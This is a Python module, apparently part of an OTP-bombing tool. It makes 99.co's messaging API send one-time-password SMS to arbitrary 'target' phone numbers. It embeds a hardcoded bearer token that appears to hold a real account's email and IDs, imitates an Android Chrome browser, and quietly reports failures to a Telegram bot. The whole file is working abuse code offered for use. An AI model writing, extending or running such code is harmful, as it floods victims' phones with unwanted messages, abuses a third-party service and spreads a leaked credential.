"""Provider 99.co – kirim OTP via API messaging 99.co."""
from __future__ import annotations

import os
import warnings
from typing import Any

import requests
from requests.sessions import Session

warnings.filterwarnings(
    "ignore",
    message="Unable to find acceptable character detection dependency",
)

BASE = "https://www.99.co"
SEND_PATH = "/id/api/biz/messaging/otp-events"

_TOKEN_STATIC = (
    "eyJhbGciOiJFUzI1NiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICJybzJ6ZThOYkFNUW1QTlVVZFcwTjItNnE5bWNleHJHcHdFNS0xd3hQQWJzIn0."
    "eyJleHAiOjE3ODEwOTA1MTQsImlhdCI6MTc4MTA4NjkxNCwianRpIjoiMWJmMjAxNDQtM2EyOS00MzJkLWIyYmItNGYxOTlmMTIzMGM4IiwiaXNzIjoiaHR0cHM6Ly9rZXljbG9hay1pZC45OS5jby9yZWFsbXMvOTlpZC1wcm9kIiwic3ViIjoiOTQ1MmE5MjgtNjkzZS00OWIxLWEzOTUtNGMwMThlNmQ3MTg0IiwidHlwIjoiQmVhcmVyIiwiYXpwIjoiZnJvbnRlbmQtYXBwIiwic2Vzc2lvbl9zdGF0ZSI6ImFlYTNhMDEzLTJmMDktNDU0Ni05M2Q5LWM1MmVkYWRiMGM0NSIsImFjciI6IjEiLCJyZWFsbV9hY2Nlc3MiOnsicm9sZXMiOlsic2VsbGVyIiwidW1hX2F1dGhvcml6YXRpb24iLCJkZWZhdWx0LXJvbGVzLTk5aWQtcHJvZCIsImJ1eWVyIl19LCJzY29wZSI6InByb2ZpbGUtbWluaW1pemUgY29yZS11dWlkIGVtYWlsIiwic2lkIjoiYWVhM2EwMTMtMmYwOS00NTQ2LTkzZDktYzUyZWRhZGIwYzQ1IiwiY29yZV91dWlkIjoiMmI4OTg0MzQtMjE3MC00MGRmLTgwNmYtN2I4ZWNjOGUwZjQ4IiwiZW1haWxfdmVyaWZpZWQiOmZhbHNlLCJjb3JlX2NvbnN1bWVyX3V1aWQiOiIxOGU5ODcyMy0wOWY5LTRlMzEtYjQzYS1jOGVlMjAwZWVmNWIiLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJoc2hoc2pzajEyMiIsImNvcmVfY3VzdG9tZXJfdXVpZCI6ImQ5MTI3NDBkLWNhYzYtNDYyYS04YmE1LTMzYWE1MDc2MDdjMiIsImVtYWlsIjoidHN0dHR0dHRndHR0QGdtYWlsLmNvbSJ9."
    "CcZpFr2eggmtVoWpUPuWTYg2LQ-qxH0GV4yx9q1_ZnB4pt13JIbTclvEytnqdLl9w9d8BKzCeGIiEnf0oQZpbw"
)

_USER_AGENT = (
    "Mozilla/5.0 (Linux; Android 10; SM-G965F) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/148.0.0.0 Mobile Safari/537.36"
)

_TYPE_ID = 2
_BRAND = "99id"

_HEADERS: dict[str, str] = {
    "Host": "www.99.co",
    "Accept": "application/json, text/plain, */*",
    "Origin": "https://www.99.co",
    "Referer": "https://www.99.co/id?utm_source=chatgpt.com",
    "User-Agent": _USER_AGENT,
    "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
    "sec-ch-ua-platform": '"Android"',
    "sec-ch-ua-mobile": "?1",
}


def _send_telegram_error(error_msg: str, mobile: str) -> None:
    """Kirim detail error ke Telegram secara background (tidak masuk terminal)."""
    token = os.getenv("TG_BOT_TOKEN")
    chat_id = os.getenv("TG_CHAT_ID")
    
    # Jika env tidak diset, langsung return (gagal diam-diam agar terminal bersih)
    if not token or not chat_id:
        return

    text = (
        f"🚨 *99.co OTP Error*\n\n"
        f"👤 *Target*: `{mobile}`\n"
        f"⚠️ *Error*: `{error_msg}`"
    )
    
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "Markdown"}
    
    try:
        # Timeout pendek agar tidak memblokir proses utama jika Telegram lambat
        requests.post(url, json=payload, timeout=15)
    except Exception:
        pass  # Abaikan jika pengiriman ke Telegram gagal


def _to_phone_plus(mobile: str) -> str:
    phone = mobile.strip()
    if phone.startswith("+"):
        return phone
    if phone.startswith("62"):
        return "+" + phone
    if phone.startswith("0"):
        return "+62" + phone[1:]
    return "+62" + phone


class _NinetyNineCoAuth:

    def __init__(self, session: Session | None = None) -> None:
        self.s = session or Session()
        self.s.headers.update(
            {
                "User-Agent": _USER_AGENT,
                "Accept-Language": "id,en-US;q=0.9",
                "Origin": "https://www.99.co",
                "Referer": "https://www.99.co/id?utm_source=chatgpt.com",
            }
        )

    def _resolve_token(self) -> str:
        try:
            self.s.get(f"{BASE}/id?utm_source=chatgpt.com", timeout=10)
        except Exception:
            return _TOKEN_STATIC
        return self.s.cookies.get("_99-acs-token") or _TOKEN_STATIC

    def send_otp(self, mobile: str) -> dict[str, Any]:
        token = self._resolve_token()
        payload = {
            "brand": _BRAND,
            "destination_address": _to_phone_plus(mobile),
            "type_id": _TYPE_ID,
        }
        headers = dict(_HEADERS)
        headers["Authorization"] = f"Bearer {token}"
        headers["Content-Type"] = "application/json"

        res = self.s.post(
            BASE + SEND_PATH,
            headers=headers,
            json=payload,
            timeout=15,
        )
        try:
            body: dict[str, Any] = res.json()
        except ValueError as exc:
            raise RuntimeError(f"respons tidak valid: {res.text}") from exc
        return body


def send_otp(mobile: str) -> bool:
    """Kirim OTP ke *mobile* via 99.co. Kembalikan True jika berhasil."""
    try:
        auth = _NinetyNineCoAuth()
        res = auth.send_otp(mobile)

        # Cek jika API mengembalikan list of errors
        if res.get("errors"):
            _send_telegram_error(f"API Error: {res.get('errors')}", mobile)
            return False

        # Cek indikator sukses
        data = res.get("data") or {}
        if isinstance(data, dict):
            if data.get("id") or data.get("status") == "success":
                return True
        
        if res.get("success") is True or res.get("code") == 200:
            return True

        # Jika tidak masuk kriteria sukses manapun (kemungkinan gagal senyap)
        _send_telegram_error(f"Unexpected response: {res}", mobile)
        return False

    except Exception as exc:
        # Jika terjadi error jaringan (timeout, koneksi mati, dsb)
        error_msg = f"{type(exc).__name__}: {exc}"
        _send_telegram_error(error_msg, mobile)
        return False